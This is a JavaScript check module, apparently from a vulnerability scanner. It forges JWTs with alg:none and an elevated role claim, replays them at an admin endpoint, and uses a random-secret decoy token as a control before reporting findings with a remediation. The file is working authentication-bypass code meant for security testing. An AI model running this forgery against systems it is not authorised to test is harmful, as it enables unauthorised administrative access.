'use strict';
const crypto = require('node:crypto');
const util = require('../util');

module.exports = {
  id: 'jwt-none',
  name: 'JWT alg:none accepted',
  category: 'API',
  severity: 'Critical',
  description: 'Fetches a legitimate token, rewrites the header to alg:none, elevates the role claim and replays it at the admin endpoint. If the server accepts the unsigned token, authentication is forgeable without a secret.',
  tags: ['jwt', 'auth-bypass', 'api'],
  params: [
    { name: 'tokenPath', label: 'Token endpoint', default: '/jwt/token', placeholder: '/api/token' },
    { name: 'adminPath', label: 'Protected endpoint', default: '/jwt/admin', placeholder: '/api/admin' },
    { name: 'roleField', label: 'Role claim', default: 'role' },
    { name: 'adminValue', label: 'Admin value', default: 'admin' },
  ],
  async run(ctx) {
    const tokenPath = String(ctx.params.tokenPath || '/jwt/token');
    const adminPath = String(ctx.params.adminPath || '/jwt/admin');
    const roleField = String(ctx.params.roleField || 'role');
    const adminValue = String(ctx.params.adminValue || 'admin');
    const tokenRes = await ctx.http(tokenPath);
    if (!tokenRes.ok) { ctx.log(`token request failed: ${tokenRes.error}`); return; }
    const tokenMatch = /eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*/.exec(String(tokenRes.body || ''));
    if (!tokenMatch) { ctx.log('no JWT in token response'); return; }
    const decoded = util.decodeJwt(tokenMatch[0]);
    if (!decoded) { ctx.log('token did not decode'); return; }
    const payload = { ...decoded.payload, [roleField]: adminValue };
    const forged = util.forgeNoneJwt(payload);
    ctx.log(`token alg=${decoded.header.alg}, replaying alg:none to ${adminPath}`);
    const res = await ctx.http(adminPath, { headers: { Authorization: `Bearer ${forged}` } });
    if (!res.ok) { ctx.log(`admin request failed: ${res.error}`); return; }
    const body = String(res.body || '');
    const accepted = res.status >= 200 && res.status < 300 && !/invalid|unauthorized|forbidden/i.test(body);
    ctx.log(`alg:none → ${res.status} accepted=${accepted}`);
    if (!accepted) return;

    /* Control: is the endpoint protected at all? If a token signed with a random
       secret ALSO reaches a 2xx, the verifier is not checking signatures and the
       finding is "no signature check", not "alg:none accepted". Reporting the
       narrower claim would understate a worse bug - and reporting alg:none when
       the route is simply public is a false positive. */
    const decoy = util.signHs256(
      { ...decoded.payload, [roleField]: adminValue },
      crypto.randomBytes(32).toString('hex'),
      { alg: 'HS256', typ: 'JWT' },
    );
    const decoyRes = await ctx.http(adminPath, { headers: { Authorization: `Bearer ${decoy}` } });
    const decoyAccepted = decoyRes.ok && decoyRes.status >= 200 && decoyRes.status < 300
      && !/invalid|unauthorized|forbidden|bad signature/i.test(String(decoyRes.body || ''));
    if (decoyAccepted) {
      ctx.log('control: a random-secret token was ALSO accepted - signatures are not verified at all');
      ctx.control('control:unrelated-token-also-accepted');
      ctx.finding({
        severity: 'Critical',
        title: 'JWT signature not verified at all (any forged token accepted)',
        endpoint: decoyRes.url,
        payload: 'alg:HS256 + random secret',
        confidence: 'confirmed',
        evidence: {
          forgedStatus: res.status,
          decoyStatus: decoyRes.status,
          originalAlg: decoded.header.alg,
          role: adminValue,
          note: 'A random-key token reached the protected response. That is broader than alg:none and is the claim to report.',
          sample: String(decoyRes.body || '').slice(0, 500),
        },
      });
      return;
    }

    /* Control: the legitimate token must NOT already carry admin access, or the
       "escalation" is just the endpoint answering the same for everyone. */
    const legit = await ctx.http(adminPath, { headers: { Authorization: `Bearer ${tokenMatch[0]}` } });
    const legitBody = String(legit.body || '');
    const legitAdmin = legit.ok && legit.status >= 200 && legit.status < 300
      && !/invalid|unauthorized|forbidden|admin|permission|role/i.test(legitBody);
    ctx.log(`control: decoy rejected (${decoyRes.status || decoyRes.error}), legit token → ${legit.status}`);
    /* The decoy rejection is the control that proves the route verifies tokens. */
    ctx.control('control:random-secret-token-rejected');
    if (legitAdmin) ctx.log('note: the legitimate token also reaches 2xx without admin text; confirm the privilege boundary by hand');

    ctx.finding({
      severity: 'Critical',
      title: 'JWT alg:none accepted (authentication bypass)',
      endpoint: res.url,
      payload: 'alg:none',
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        originalAlg: decoded.header.alg,
        role: adminValue,
        decoyRejected: decoyRes.status || decoyRes.error,
        legitTokenStatus: legit.status || legit.error,
        sample: body.slice(0, 500),
      },
      note: legitAdmin
        ? 'The forged token worked and the legitimate token also answered 2xx - confirm the actual privilege boundary by hand before submitting.'
        : 'Reproduce: fetch a token, set header alg to "none", elevate the role claim, drop the signature, and replay. The server accepted it without a secret.',
      remediation: 'Reject alg:none and any token without a verifiable signature. Pin the accepted algorithm per key and never let the token header choose it.',
    });
  },
};
